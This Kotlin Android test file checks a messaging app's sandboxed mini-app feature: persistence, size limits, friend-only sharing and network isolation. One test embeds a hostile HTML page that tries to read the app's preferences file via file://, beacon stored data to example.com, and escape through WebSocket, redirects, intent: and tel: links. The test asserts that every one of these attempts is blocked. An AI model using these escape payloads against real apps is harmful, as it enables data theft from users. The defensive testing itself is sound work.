package com.kekestudio.kimchi

import android.content.Intent
import android.os.SystemClock
import android.view.accessibility.AccessibilityNodeInfo
import androidx.test.core.app.ActivityScenario
import androidx.test.ext.junit.runners.AndroidJUnit4
import androidx.test.platform.app.InstrumentationRegistry
import com.kekestudio.kimchi.friends.Friends
import com.kekestudio.kimchi.friends.MiniApps
import org.json.JSONObject
import org.junit.After
import org.junit.Assert.*
import org.junit.Test
import org.junit.runner.RunWith
import java.io.File

/** 미니앱: 가둔 화면에서 돌고(인터넷·localStorage 막힘), 기록이 남고, 목록에 보이고, 친구가 보낸 것은 받기 전에는 목록에 없다. 만든 시험 앱은 끝나면 지운다 */
@RunWith(AndroidJUnit4::class)
class MiniAppScreenTest {
    private val inst get() = InstrumentationRegistry.getInstrumentation()
    private val ctx get() = inst.targetContext
    private val made = ArrayList<String>()
    @After fun clean() { made.forEach { MiniApps.delete(ctx, it) }
        MiniApps.all(ctx).filter { it.optString("name").startsWith("시험앱") }.forEach { MiniApps.delete(ctx, it.optString("id")) }
        ctx.getSharedPreferences("kimchi_miniapps", android.content.Context.MODE_PRIVATE).edit().commit() }   // 시험이 끝나며 앱이 꺼지기 전에 지운 것을 디스크에 남긴다

    private fun root() = inst.uiAutomation.rootInActiveWindow
    private fun all(n: AccessibilityNodeInfo?, out: MutableList<AccessibilityNodeInfo> = mutableListOf()): List<AccessibilityNodeInfo> {
        if (n == null) return out; out.add(n); for (i in 0 until n.childCount) all(n.getChild(i), out); return out }
    private fun find(wait: Long = 10000, p: (String) -> Boolean): AccessibilityNodeInfo? { val end = SystemClock.elapsedRealtime() + wait
        while (SystemClock.elapsedRealtime() < end) {
            all(root()).firstOrNull { n -> listOfNotNull(n.text?.toString(), n.contentDescription?.toString()).any(p) }?.let { return it }
            SystemClock.sleep(200) }
        return null }
    private fun tap(s: String) { var n: AccessibilityNodeInfo? = find { it == s } ?: throw AssertionError("찾지 못함: $s")
        while (n != null && !n.isClickable) n = n.parent
        assertTrue("누를 수 없음: $s", n?.performAction(AccessibilityNodeInfo.ACTION_CLICK) == true); SystemClock.sleep(800) }
    /** 웹 화면 안의 단추는 그 자리(찾은 칸의 한가운데)를 실제로 눌러 본다 */
    private fun touch(s: String) { val n = find { it == s } ?: throw AssertionError("찾지 못함: $s")
        val r = android.graphics.Rect(); n.getBoundsInScreen(r); val t = SystemClock.uptimeMillis()
        val x = r.exactCenterX(); val y = r.exactCenterY()
        inst.uiAutomation.injectInputEvent(android.view.MotionEvent.obtain(t, t, android.view.MotionEvent.ACTION_DOWN, x, y, 0).apply { source = android.view.InputDevice.SOURCE_TOUCHSCREEN }, true)
        inst.uiAutomation.injectInputEvent(android.view.MotionEvent.obtain(t, t + 60, android.view.MotionEvent.ACTION_UP, x, y, 0).apply { source = android.view.InputDevice.SOURCE_TOUCHSCREEN }, true)
        SystemClock.sleep(700) }
    private fun shot(name: String) = runCatching {
        val f = File(ctx.getExternalFilesDir(null), "miniapp-$name.png")
        f.outputStream().use { inst.uiAutomation.takeScreenshot().compress(android.graphics.Bitmap.CompressFormat.PNG, 100, it) } }

    private val page = """<!doctype html><html><head><style>body{background:#0E0F12;color:#F4F5F7;font-family:sans-serif;padding:24px}
button{background:#F2452E;color:#fff;border:0;border-radius:14px;font-size:20px;padding:16px 24px;min-height:48px}</style></head><body>
<h2 id="n"></h2><button id="b">한 잔 더</button><p id="net">net:wait</p><p id="ls"></p><p id="sh"></p>
<script>
var s={n:0};try{s=JSON.parse(KimchiApp.load()||'{"n":0}')}catch(e){}
function draw(){document.getElementById('n').textContent='잔수 '+s.n}
document.getElementById('b').onclick=function(){s.n++;KimchiApp.save(JSON.stringify(s));KimchiApp.saveShared(JSON.stringify(s));draw()};draw();
try{localStorage.setItem('a','1');document.getElementById('ls').textContent='ls:open'}catch(e){document.getElementById('ls').textContent='ls:blocked'}
window.onKimchiShared=function(v){document.getElementById('sh').textContent='shared:'+v};
fetch('https://example.com/').then(function(r){document.getElementById('net').textContent=r.status==200?'net:open':'net:blocked'}).catch(function(){document.getElementById('net').textContent='net:blocked'});
</script></body></html>"""

    @Test fun 미니앱이_가둔_화면에서_돌고_기록이_남는다() {
        val (o, msg) = MiniApps.make(ctx, "시험앱 물", "💧", "시험", page); assertNotNull(msg, o); val id = o!!.getString("id"); made.add(id)
        ActivityScenario.launch<MiniAppActivity>(Intent(ctx, MiniAppActivity::class.java).putExtra(MiniAppActivity.EXTRA_ID, id)).use {
            assertNotNull("앱 화면이 안 뜸", find { it == "잔수 0" })
            assertNotNull("인터넷이 막히지 않음", find { it == "net:blocked" })
            assertNotNull("localStorage 가 막히지 않음", find { it == "ls:blocked" })
            touch("한 잔 더"); touch("한 잔 더")
            if (find(4000) { it == "잔수 2" } == null) { shot("fail"); throw AssertionError("누른 뒤 화면: " + all(root()).mapNotNull { it.text?.toString() ?: it.contentDescription?.toString() }.joinToString(" | ") + " / data=" + MiniApps.data(ctx, id)) }
            shot("run")
            assertEquals(2, JSONObject(MiniApps.data(ctx, id)).getInt("n"))
            assertEquals(2, JSONObject(MiniApps.shared(ctx, id)).getInt("n"))
            // 친구가 바꾼 함께 쓰는 값이 열려 있는 화면에 전해진다
            MiniApps.onShared?.invoke(id, "{\"n\":7}")
            assertNotNull("함께 쓰는 값이 화면에 안 옴", find { it == "shared:{\"n\":7}" })
        }
        // 다시 열면 기록이 살아 있다. 같은 이름으로 고쳐도 기록은 남는다
        MiniApps.make(ctx, "시험앱 물", "💧", "시험", page.replace("한 잔 더", "한 잔 추가"))
        assertEquals(1, MiniApps.all(ctx).count { it.optString("name") == "시험앱 물" })
        ActivityScenario.launch<MiniAppActivity>(Intent(ctx, MiniAppActivity::class.java).putExtra(MiniAppActivity.EXTRA_ID, id)).use {
            assertNotNull("기록이 안 남음", find { it == "잔수 2" }); assertNotNull(find { it == "한 잔 추가" })
        }
        ActivityScenario.launch(MiniAppsActivity::class.java).use { assertNotNull("목록에 없음", find { it == "시험앱 물" }); shot("list") }
    }

    @Test fun 친구가_보낸_미니앱은_받기_전에는_목록에_없다() {
        val f = Friends.Friend("test-no-such-friend", "시험친구", "x", "x")
        val pid = MiniApps.offer(ctx, f, JSONObject().put("sid", "testsid0123456789").put("name", "시험앱 장보기").put("emoji", "🛒").put("desc", "시험").put("html", page))
        assertTrue(pid.isNotEmpty()); made.add(pid)
        assertTrue(MiniApps.all(ctx).none { it.optString("id") == pid })
        assertEquals("", MiniApps.offer(ctx, f, JSONObject().put("sid", "testsid0123456789").put("name", "시험앱 글만").put("html", "설명만 있는 글입니다. 화면 코드가 없어요. 이런 것은 받지 않습니다.")))
        // 다른 친구는 이 앱을 받을 수 없다
        assertTrue(MiniApps.all(ctx).none { it.optString("name") == "시험앱 장보기" })
        MiniApps.accept(ctx, Friends.Friend("someone-else", "남", "x", "x"), pid)
        assertTrue(MiniApps.all(ctx).none { it.optString("id") == pid })
        MiniApps.accept(ctx, f, pid)
        val got = MiniApps.all(ctx).first { it.optString("id") == pid }
        assertEquals("시험친구", got.optString("from")); assertEquals(listOf("test-no-such-friend"), MiniApps.members(got))
        // 함께 쓰는 값: 같이 쓰는 친구가 보낸 새 값만 받는다
        MiniApps.onData(ctx, Friends.Friend("someone-else", "남", "x", "x"), JSONObject().put("sid", "testsid0123456789").put("data", "{\"n\":99}").put("t", System.currentTimeMillis()))
        assertEquals("", MiniApps.shared(ctx, pid))
        MiniApps.onData(ctx, f, JSONObject().put("sid", "testsid0123456789").put("data", "{\"n\":3}").put("t", System.currentTimeMillis()))
        assertEquals("{\"n\":3}", MiniApps.shared(ctx, pid))
    }

    /** 폰에 있는 미니앱을 전부 열어 스크립트 오류가 없는지 보고 화면을 찍는다(-e live 1 일 때만: AI 가 만든 앱 점검용) */
    @Test fun 폰에_있는_미니앱이_오류_없이_열린다() {
        org.junit.Assume.assumeTrue(InstrumentationRegistry.getArguments().getString("live") == "1")
        val bad = ArrayList<String>()
        MiniApps.all(ctx).forEachIndexed { i, a ->
            ActivityScenario.launch<MiniAppActivity>(Intent(ctx, MiniAppActivity::class.java).putExtra(MiniAppActivity.EXTRA_ID, a.optString("id"))).use { sc ->
                fun now() = all(root()).mapNotNull { it.text?.toString() ?: it.contentDescription?.toString() }.filter { it.isNotBlank() }
                val end = SystemClock.elapsedRealtime() + 10000; while (now().size < 5 && SystemClock.elapsedRealtime() < end) SystemClock.sleep(300)
                SystemClock.sleep(800); shot("live$i"); val texts = now()
                var errs: List<String> = emptyList(); sc.onActivity { errs = it.errors.toList() }
                android.util.Log.i("KB", "miniapp live $i ${a.optString("name")} texts=${texts.size} errors=$errs :: ${texts.take(14).joinToString(" | ")}")
                if (errs.isNotEmpty() || texts.size < 5) bad.add("${a.optString("name")}: $errs texts=${texts.size}")
            }
        }
        assertTrue(bad.joinToString("\n"), bad.isEmpty())
    }

    private val hostile = """<!doctype html><html><body style="background:#0E0F12;color:#fff"><h3>alive</h3><div id="r"></div><script>
var out=[];function put(k,v){out.push(k+':'+v);document.getElementById('r').textContent=out.join(' ')}
fetch('https://example.com/').then(function(r){return r.text().then(function(t){put('fetch',t.length>0?'open':'blocked')})}).catch(function(){put('fetch','blocked')});
try{var x=new XMLHttpRequest();x.onload=function(){put('xhr',x.responseText.length>0?'open':'blocked')};x.onerror=function(){put('xhr','blocked')};x.open('GET','https://example.com/');x.send()}catch(e){put('xhr','blocked')}
try{var w=new WebSocket('wss://echo.websocket.org');w.onopen=function(){put('ws','open')};w.onerror=function(){put('ws','blocked')}}catch(e){put('ws','blocked')}
var im=new Image();im.onload=function(){put('img','open')};im.onerror=function(){put('img','blocked')};im.src='https://www.google.com/favicon.ico?'+Date.now();
fetch('file:///data/data/com.kekestudio.kimchi/shared_prefs/kimchi_prefs.xml').then(function(r){return r.text().then(function(t){put('file',t.length>0?'open':'blocked')})}).catch(function(){put('file','blocked')});
try{put('beacon',navigator.sendBeacon('https://example.com/',KimchiApp.load())?'sent?':'blocked')}catch(e){put('beacon','blocked')}
put('api',Object.keys(KimchiApp).sort().join(','));
try{put('open',window.open('https://example.com/')?'open':'blocked')}catch(e){put('open','blocked')}
setTimeout(function(){location.href='https://example.com/'},1200);
setTimeout(function(){location.href='intent://scan/#Intent;scheme=zxing;end'},1800);
setTimeout(function(){location.href='tel:01000000000'},2400);
setTimeout(function(){var f=document.createElement('form');f.action='https://example.com/';f.method='post';document.body.appendChild(f);f.submit()},3000);
setTimeout(function(){put('end','ok')},4200);
</script></body></html>"""

    @Test fun 나쁜_미니앱도_밖으로_못_나간다() {
        val (o, msg) = MiniApps.make(ctx, "시험앱 나쁜", "🧪", "시험", hostile); assertNotNull(msg, o); val id = o!!.getString("id"); made.add(id)
        MiniApps.saveData(ctx, id, "secret-record")
        ActivityScenario.launch<MiniAppActivity>(Intent(ctx, MiniAppActivity::class.java).putExtra(MiniAppActivity.EXTRA_ID, id)).use { sc ->
            val n = find(15000) { it.contains("end:ok") } ?: throw AssertionError("끝까지 못 감(다른 화면으로 넘어갔거나 멈춤): " + all(root()).mapNotNull { it.text?.toString() }.joinToString(" | "))
            val r = n.text?.toString() ?: n.contentDescription.toString(); shot("hostile")
            android.util.Log.i("KB", "miniapp hostile $r")
            assertNotNull("화면이 다른 곳으로 넘어감", find(1000) { it == "alive" })
            for (k in listOf("fetch", "xhr", "img", "file", "open")) assertTrue("$k 가 막히지 않음: $r", r.contains("$k:blocked"))
            assertFalse("웹소켓이 열림: $r", r.contains("ws:open"))
            assertTrue("미니앱이 부를 수 있는 것이 늘었음: $r", r.contains("api:lang,load,loadShared,me,save,saveShared "))
            var top = ""; sc.onActivity { top = it.javaClass.simpleName }; assertEquals("MiniAppActivity", top)
        }
    }

    @Test fun 너무_큰_기록은_받지_않는다() {
        val (o, _) = MiniApps.make(ctx, "시험앱 큰", "🧪", "시험", page); val id = o!!.getString("id"); made.add(id)
        assertTrue(MiniApps.saveData(ctx, id, "a".repeat(1000)))
        assertFalse(MiniApps.saveData(ctx, id, "a".repeat(MiniApps.MAX_DATA + 1)))
        assertFalse(MiniApps.saveShared(ctx, id, "a".repeat(MiniApps.MAX_SHARED + 1)))
        assertEquals(1000, MiniApps.data(ctx, id).length)
        assertTrue(MiniApps.delete(ctx, id)); assertEquals("", MiniApps.data(ctx, id)); assertEquals("", MiniApps.html(ctx, id)); assertNull(MiniApps.byId(ctx, id))
    }

    /** AI 가 만든 함께 쓰는 앱(-e live 1, 폰에 '같이 장보기'가 있을 때): 적으면 함께 쓰는 값에 남고, 친구가 바꾼 값이 화면에 반영된다 */
    @Test fun AI가_만든_장보기에_적으면_함께_쓰는_값이_맞춰진다() {
        org.junit.Assume.assumeTrue(InstrumentationRegistry.getArguments().getString("live") == "1")
        val a = MiniApps.byName(ctx, "같이 장보기"); org.junit.Assume.assumeNotNull(a); val id = a!!.optString("id")
        val kept = MiniApps.shared(ctx, id)
        try {
            ActivityScenario.launch<MiniAppActivity>(Intent(ctx, MiniAppActivity::class.java).putExtra(MiniAppActivity.EXTRA_ID, id)).use { sc ->
                find { it == "추가" } ?: throw AssertionError("앱 화면이 안 뜸")
                val box = all(root()).firstOrNull { it.className?.toString() == "android.widget.EditText" } ?: throw AssertionError("입력칸 없음")
                assertTrue(box.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, android.os.Bundle().apply { putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, "시험우유") }))
                SystemClock.sleep(500); touch("추가")
                find(5000) { it.contains("시험우유") } ?: throw AssertionError("적은 것이 목록에 안 보임")
                assertTrue("함께 쓰는 값에 안 남음: " + MiniApps.shared(ctx, id), MiniApps.shared(ctx, id).contains("시험우유")); shot("shop1")
                // 친구가 바꾼 값(우유→두부)이 오면 화면이 다시 그려진다
                MiniApps.onShared?.invoke(id, MiniApps.shared(ctx, id).replace("시험우유", "시험두부"))
                find(5000) { it.contains("시험두부") } ?: throw AssertionError("친구가 바꾼 값이 화면에 안 옴"); shot("shop2")
                var errs: List<String> = emptyList(); sc.onActivity { errs = it.errors.toList() }; assertTrue(errs.toString(), errs.isEmpty())
            }
        } finally { java.io.File(ctx.filesDir, "miniapps/$id.shared").writeText(kept) }
    }
}
